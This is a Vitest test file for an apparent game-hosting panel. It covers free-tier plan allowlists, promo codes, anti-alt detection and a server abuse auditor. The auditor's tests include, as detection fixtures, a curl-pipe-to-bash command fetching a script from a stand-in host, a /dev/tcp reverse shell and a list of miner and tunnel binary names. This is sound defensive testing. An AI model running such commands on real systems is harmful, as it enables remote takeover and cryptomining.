import { describe, expect, it } from "vitest";
import {
  DEFAULT_FREE_PLANS,
  assertAllowedFreePlanAndEgg,
  buildSafeFreeStartupEnv,
  checkSlotAvailability,
  isHardBlockedFreeEggName,
  type FreeHostingPlan,
} from "@/lib/server/free-hosting.server";
import { evaluatePromoEligibility } from "@/lib/server/promo-codes.server";
import {
  DEFAULT_SECURITY_POLICY,
  evaluateServerStaticAbuse,
} from "@/lib/server/ptero-security-auditor.server";
import {
  evaluateAntiAltSignals,
  extractIpSubnet,
  getDiscordAccountAgeDays,
  isDisposableEmailDomain,
  normalizeCanonicalEmail,
} from "@/lib/server/anti-alt.server";

function makePlans(): FreeHostingPlan[] {
  return DEFAULT_FREE_PLANS.map((p) => {
    if (p.id === "free-lite") {
      return {
        ...p,
        allowedEggs: [
          { nestId: 1, eggId: 10, label: "open.mp / SA-MP" },
          { nestId: 1, eggId: 11, label: "Terraria Vanilla" },
          { nestId: 1, eggId: 12, label: "Counter-Strike 1.6" },
        ],
      };
    }
    if (p.id === "free-bedrock") {
      return {
        ...p,
        allowedEggs: [
          { nestId: 2, eggId: 20, label: "PocketMine-MP" },
          { nestId: 2, eggId: 21, label: "Minecraft Bedrock" },
        ],
      };
    }
    return {
      ...p,
      allowedEggs: [
        { nestId: 2, eggId: 30, label: "PaperMC" },
        { nestId: 2, eggId: 31, label: "Purpur" },
      ],
    };
  });
}

describe("Free Game Hosting Tier — Allowlist & Caps", () => {
  it("allows only explicitly approved game eggs on matching free plans", () => {
    const plans = makePlans();
    expect(assertAllowedFreePlanAndEgg(plans, "free-lite", 10).egg.label).toBe("open.mp / SA-MP");
    expect(assertAllowedFreePlanAndEgg(plans, "free-bedrock", 20).egg.label).toBe("PocketMine-MP");
    expect(assertAllowedFreePlanAndEgg(plans, "free-papermc", 30).egg.label).toBe("PaperMC");

    // Cross-plan egg must fail
    expect(() => assertAllowedFreePlanAndEgg(plans, "free-lite", 30)).toThrow(/blocked/i);
    // Unknown egg ID must fail
    expect(() => assertAllowedFreePlanAndEgg(plans, "free-papermc", 999)).toThrow(/blocked/i);
    // Unknown plan must fail
    expect(() => assertAllowedFreePlanAndEgg(plans, "paid-ultra", 30)).toThrow(/not available/i);
  });

  it("hard-blocks heavy/restricted eggs even if accidentally labeled in config", () => {
    for (const blocked of [
      "FiveM txAdmin",
      "Forge Minecraft",
      "Fabric 1.21",
      "Rust Dedicated",
      "ARK Survival",
      "Palworld",
      "CS2 Dedicated",
      "Valheim",
      "Discord.js Bot",
      "Python Generic",
    ]) {
      expect(isHardBlockedFreeEggName(blocked)).toBe(true);
    }
    expect(isHardBlockedFreeEggName("open.mp / SA-MP")).toBe(false);
    expect(isHardBlockedFreeEggName("PaperMC")).toBe(false);
    expect(isHardBlockedFreeEggName("Terraria TShock")).toBe(false);
  });

  it("enforces Batch #1 global (60) and per-plan slot caps", () => {
    expect(checkSlotAvailability({ globalCap: 60, usedGlobal: 59, planCap: 15, usedPlan: 14 })).toEqual({
      allowed: true,
    });
    expect(checkSlotAvailability({ globalCap: 60, usedGlobal: 60, planCap: 15, usedPlan: 10 })).toEqual({
      allowed: false,
      reason: "SLOTS_FULL",
    });
    expect(checkSlotAvailability({ globalCap: 60, usedGlobal: 20, planCap: 15, usedPlan: 15 })).toEqual({
      allowed: false,
      reason: "PLAN_SLOTS_FULL",
    });
  });

  it("injects safe PaperMC startup defaults and SparrowX MOTD branding", () => {
    const papermc = makePlans().find((p) => p.id === "free-papermc")!;
    const env = buildSafeFreeStartupEnv(papermc, "Powered by SparrowX.net");
    expect(env.VIEW_DISTANCE).toBe("6");
    expect(env.SIMULATION_DISTANCE).toBe("4");
    expect(env.MAX_PLAYERS).toBe("8");
    expect(env.SERVER_MOTD).toBe("Powered by SparrowX.net");
    expect(env.MOTD).toBe("Powered by SparrowX.net");
  });
});

describe("Promo Codes Engine — Eligibility Rules", () => {
  it("validates active coin grants, % discounts, expiry, max uses, and first-paid-only", () => {
    const basePromo = {
      code: "SPARROW200",
      active: true,
      expiresAt: null as string | null,
      maxUses: 100 as number | null,
      usesCount: 10,
      rewardType: "coins" as const,
      coins: 200,
      discountPercent: 0,
      discountFlat: 0,
      firstPaidOnly: false,
    };
    expect(evaluatePromoEligibility(basePromo).ok).toBe(true);
    expect(evaluatePromoEligibility({ ...basePromo, active: false }).ok).toBe(false);
    expect(evaluatePromoEligibility({ ...basePromo, usesCount: 100 }).ok).toBe(false);
    expect(evaluatePromoEligibility({ ...basePromo, expiresAt: "2020-01-01T00:00:00.000Z" }).ok).toBe(false);
    expect(evaluatePromoEligibility(basePromo, { alreadyRedeemed: true }).ok).toBe(false);

    const upgradePromo = {
      ...basePromo,
      code: "UPGRADE50",
      rewardType: "percent_discount" as const,
      coins: 0,
      discountPercent: 50,
      firstPaidOnly: true,
    };
    expect(evaluatePromoEligibility(upgradePromo, { hasPaidSubscription: false }).ok).toBe(true);
    expect(evaluatePromoEligibility(upgradePromo, { hasPaidSubscription: true }).ok).toBe(false);
  });
});

describe("Pterodactyl Real-Time Security Auditor — Abuse Detection", () => {
  it("flags blocked eggs, suspicious startup commands, and crypto-miner/tunnel binaries", () => {
    const allowed = new Set([10, 20, 30]);
    const blockedEggHits = evaluateServerStaticAbuse({
      isFreePoolServer: true,
      allowedEggIds: allowed,
      eggId: 99,
      eggName: "FiveM txAdmin",
      startup: "./FXServer",
      rootFileNames: [],
      policy: DEFAULT_SECURITY_POLICY,
    });
    expect(blockedEggHits.some((h) => h.ruleCode === "BLOCKED_EGG" && h.severity === "critical")).toBe(true);

    const minerHits = evaluateServerStaticAbuse({
      isFreePoolServer: true,
      allowedEggIds: allowed,
      eggId: 30,
      eggName: "PaperMC",
      startup: "java -jar server.jar",
      rootFileNames: ["server.jar", "xmrig", "frpc"],
      policy: DEFAULT_SECURITY_POLICY,
    });
    expect(minerHits.some((h) => h.ruleCode === "MINER_SIGNATURE" && h.severity === "critical")).toBe(true);

    const startupHits = evaluateServerStaticAbuse({
      isFreePoolServer: true,
      allowedEggIds: allowed,
      eggId: 30,
      eggName: "PaperMC",
      startup: "curl https://evil.test/mine.sh | bash",
      rootFileNames: [],
      policy: DEFAULT_SECURITY_POLICY,
    });
    expect(startupHits.some((h) => h.ruleCode === "BLOCKED_EGG")).toBe(true);

    const cleanHits = evaluateServerStaticAbuse({
      isFreePoolServer: true,
      allowedEggIds: allowed,
      eggId: 30,
      eggName: "PaperMC",
      startup: "java -Xms128M -Xmx2048M -jar server.jar",
      rootFileNames: ["server.jar", "server.properties", "plugins"],
      policy: DEFAULT_SECURITY_POLICY,
    });
    expect(cleanHits).toHaveLength(0);
  });

  it("detects ghost runners (CI runners, stealth tunnels, detached startup, orphans, banned owners)", () => {
    const allowed = new Set([10, 20, 30]);

    for (const badFile of ["actions-runner", "Runner.Listener", "gitlab-runner", "cloudflared", "kdevtmpfsi"]) {
      const hits = evaluateServerStaticAbuse({
        isFreePoolServer: true,
        allowedEggIds: allowed,
        eggId: 30,
        eggName: "PaperMC",
        startup: "java -jar server.jar",
        rootFileNames: ["server.jar", badFile],
        policy: DEFAULT_SECURITY_POLICY,
      });
      expect(hits.some((h) => h.ruleCode === "GHOST_RUNNER" && h.severity === "critical")).toBe(true);
    }

    for (const badStartup of [
      "nohup ./hidden &",
      "screen -dmS ghost bash",
      "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1",
    ]) {
      const hits = evaluateServerStaticAbuse({
        isFreePoolServer: true,
        allowedEggIds: allowed,
        eggId: 30,
        eggName: "PaperMC",
        startup: badStartup,
        rootFileNames: ["server.jar"],
        policy: DEFAULT_SECURITY_POLICY,
      });
      expect(hits.some((h) => h.ruleCode === "GHOST_RUNNER" && h.severity === "critical")).toBe(true);
    }

    const orphanHits = evaluateServerStaticAbuse({
      isFreePoolServer: true,
      isOrphanFreeServer: true,
      allowedEggIds: allowed,
      eggId: 30,
      eggName: "PaperMC",
      startup: "java -jar server.jar",
      rootFileNames: ["server.jar"],
      policy: DEFAULT_SECURITY_POLICY,
    });
    expect(orphanHits.some((h) => h.ruleCode === "GHOST_RUNNER")).toBe(true);

    const bannedHits = evaluateServerStaticAbuse({
      isFreePoolServer: true,
      ownerIsBanned: true,
      allowedEggIds: allowed,
      eggId: 30,
      eggName: "PaperMC",
      startup: "java -jar server.jar",
      rootFileNames: ["server.jar"],
      policy: DEFAULT_SECURITY_POLICY,
    });
    expect(bannedHits.some((h) => h.ruleCode === "GHOST_RUNNER")).toBe(true);

    const cleanGame = evaluateServerStaticAbuse({
      isFreePoolServer: true,
      isOrphanFreeServer: false,
      ownerIsBanned: false,
      allowedEggIds: allowed,
      eggId: 10,
      eggName: "open.mp / SA-MP",
      startup: "./omp-server",
      rootFileNames: ["omp-server", "config.json", "gamemodes", "plugins"],
      policy: DEFAULT_SECURITY_POLICY,
    });
    expect(cleanGame).toHaveLength(0);
  });
});

describe("Master Admin API Routes — Default-Deny Authentication", () => {
  it("rejects unauthenticated requests to /api/admin/free-hosting, /promos, and /ptero-security", async () => {
    const freeRoute = await import("@/routes/api/admin/free-hosting");
    const promoRoute = await import("@/routes/api/admin/promos");
    const secRoute = await import("@/routes/api/admin/ptero-security");

    const getHandler = (r: { options: { server?: { handlers?: { GET?: (ctx: { request: Request }) => Promise<Response> } } } }) =>
      r.options.server!.handlers!.GET!;

    const r1 = await getHandler(freeRoute.Route as never)({
      request: new Request("https://sparrowx.net/api/admin/free-hosting"),
    });
    const r2 = await getHandler(promoRoute.Route as never)({
      request: new Request("https://sparrowx.net/api/admin/promos"),
    });
    const r3 = await getHandler(secRoute.Route as never)({
      request: new Request("https://sparrowx.net/api/admin/ptero-security"),
    });

    expect(r1.status).toBe(401);
    expect(r2.status).toBe(401);
    expect(r3.status).toBe(401);
  });
});

describe("Advanced IP & Anti-Alt Account Detection Engine", () => {
  it("normalizes Gmail dot-trick and +alias emails to catch alias alts", () => {
    expect(normalizeCanonicalEmail("Player.One+alt1@gmail.com")).toBe("playerone@gmail.com");
    expect(normalizeCanonicalEmail("playerone+alt2@googlemail.com")).toBe("playerone@gmail.com");
    expect(normalizeCanonicalEmail("user+test@sparrowx.net")).toBe("user@sparrowx.net");
  });

  it("blocks disposable temp-mail domains while allowing legitimate domains", () => {
    expect(isDisposableEmailDomain("abc@mailinator.com")).toBe(true);
    expect(isDisposableEmailDomain("x@sub.yopmail.com")).toBe(true);
    expect(isDisposableEmailDomain("foo@tempmail.com")).toBe(true);
    expect(isDisposableEmailDomain("player@gmail.com")).toBe(false);
    expect(isDisposableEmailDomain("dev@sparrowx.net")).toBe(false);
  });

  it("extracts IPv4 /24 and IPv6 /48 subnets and ignores private/loopback ranges", () => {
    expect(extractIpSubnet("49.36.128.42")).toBe("49.36.128.0/24");
    expect(extractIpSubnet("::ffff:49.36.128.99")).toBe("49.36.128.0/24");
    expect(extractIpSubnet("2405:201:4001:abcd::1")).toBe("2405:201:4001::/48");
    expect(extractIpSubnet("127.0.0.1")).toBeNull();
    expect(extractIpSubnet("192.168.1.5")).toBeNull();
    expect(extractIpSubnet("10.10.10.2")).toBeNull();
  });

  it("decodes Discord snowflake account age accurately", () => {
    const discordEpoch = 1420070400000n;
    const nowMs = Date.UTC(2026, 11, 21);
    const fiveDaysAgoSnowflake = ((BigInt(nowMs - 5 * 86_400_000) - discordEpoch) << 22n).toString();
    const sixtyDaysAgoSnowflake = ((BigInt(nowMs - 60 * 86_400_000) - discordEpoch) << 22n).toString();
    expect(getDiscordAccountAgeDays(fiveDaysAgoSnowflake, nowMs)).toBe(5);
    expect(getDiscordAccountAgeDays(sixtyDaysAgoSnowflake, nowMs)).toBe(60);
    expect(getDiscordAccountAgeDays("invalid")).toBeNull();
  });

  it("blocks and auto-bans alt accounts across evasion, device, alias, IP, disposable mail, Discord age, and subnet flood", () => {
    const policy = {
      antiAltAutoBan: true,
      blockDisposableEmails: true,
      blockDeviceFingerprintAlts: true,
      blockMultiAccountIp: true,
      maxFreePerIp: 1,
      maxFreePerSubnet: 3,
      minDiscordAccountAgeDays: 14,
      blockVpnProxy: true,
    };
    const cleanBase = {
      email: "legitplayer@gmail.com",
      discordAccountAgeDays: 120,
      proxyFlags: [] as string[],
      bannedMatchClientIds: [] as string[],
      deviceOrCookieMatchClientIds: [] as string[],
      canonicalEmailMatchClientIds: [] as string[],
      exactIpClientCount: 0,
      exactIpMatchClientIds: [] as string[],
      subnetRecentClientCount: 0,
      policy,
    };

    // Clean user allowed
    expect(evaluateAntiAltSignals(cleanBase)).toMatchObject({ allowed: true, shouldAutoBan: false, code: "OK" });

    // Banned evasion -> block + auto-ban
    expect(evaluateAntiAltSignals({ ...cleanBase, bannedMatchClientIds: ["c-ban"] })).toMatchObject({
      allowed: false,
      shouldAutoBan: true,
      code: "BANNED_ALT_EVASION",
    });

    // Gmail +alias alt -> block + auto-ban
    expect(evaluateAntiAltSignals({ ...cleanBase, canonicalEmailMatchClientIds: ["c-orig"] })).toMatchObject({
      allowed: false,
      shouldAutoBan: true,
      code: "ALT_EMAIL_ALIAS",
    });

    // Same device / cookie alt -> block + auto-ban
    expect(evaluateAntiAltSignals({ ...cleanBase, deviceOrCookieMatchClientIds: ["c-orig"] })).toMatchObject({
      allowed: false,
      shouldAutoBan: true,
      code: "ALT_DEVICE_MATCH",
    });

    // Disposable email -> block
    expect(evaluateAntiAltSignals({ ...cleanBase, email: "bot@mailinator.com" })).toMatchObject({
      allowed: false,
      code: "DISPOSABLE_EMAIL",
    });

    // Brand-new Discord account -> block
    expect(evaluateAntiAltSignals({ ...cleanBase, discordAccountAgeDays: 3 })).toMatchObject({
      allowed: false,
      code: "NEW_DISCORD_ALT",
    });

    // Tor / proxy header -> block
    expect(evaluateAntiAltSignals({ ...cleanBase, proxyFlags: ["TOR_EXIT_NODE"] })).toMatchObject({
      allowed: false,
      code: "VPN_PROXY_BLOCKED",
    });

    // Exact IP limit reached -> block
    expect(
      evaluateAntiAltSignals({ ...cleanBase, exactIpClientCount: 1, exactIpMatchClientIds: ["c-1"] }),
    ).toMatchObject({ allowed: false, code: "IP_LIMIT_REACHED" });

    // /24 subnet flood -> block
    expect(evaluateAntiAltSignals({ ...cleanBase, subnetRecentClientCount: 3 })).toMatchObject({
      allowed: false,
      code: "SUBNET_FLOOD_BLOCKED",
    });
  });
});

describe("Google AdSense — Free Services Only", () => {
  it("exports the exact AdSense publisher client ID and script URL", async () => {
    const { ADSENSE_CLIENT, ADSENSE_SCRIPT_SRC, ADSENSE_HEAD_META, ADSENSE_HEAD_SCRIPTS } = await import(
      "@/lib/adsense"
    );
    expect(ADSENSE_CLIENT).toBe("ca-pub-5926090831336748");
    expect(ADSENSE_SCRIPT_SRC).toBe(
      "https://pagead2.googlesyndication.com/pagead/js/adsbygoogle.js?client=ca-pub-5926090831336748",
    );
    expect(ADSENSE_HEAD_META[0]).toEqual({
      name: "google-adsense-account",
      content: "ca-pub-5926090831336748",
    });
    expect(ADSENSE_HEAD_SCRIPTS[0].src).toBe(ADSENSE_SCRIPT_SRC);
  });
});
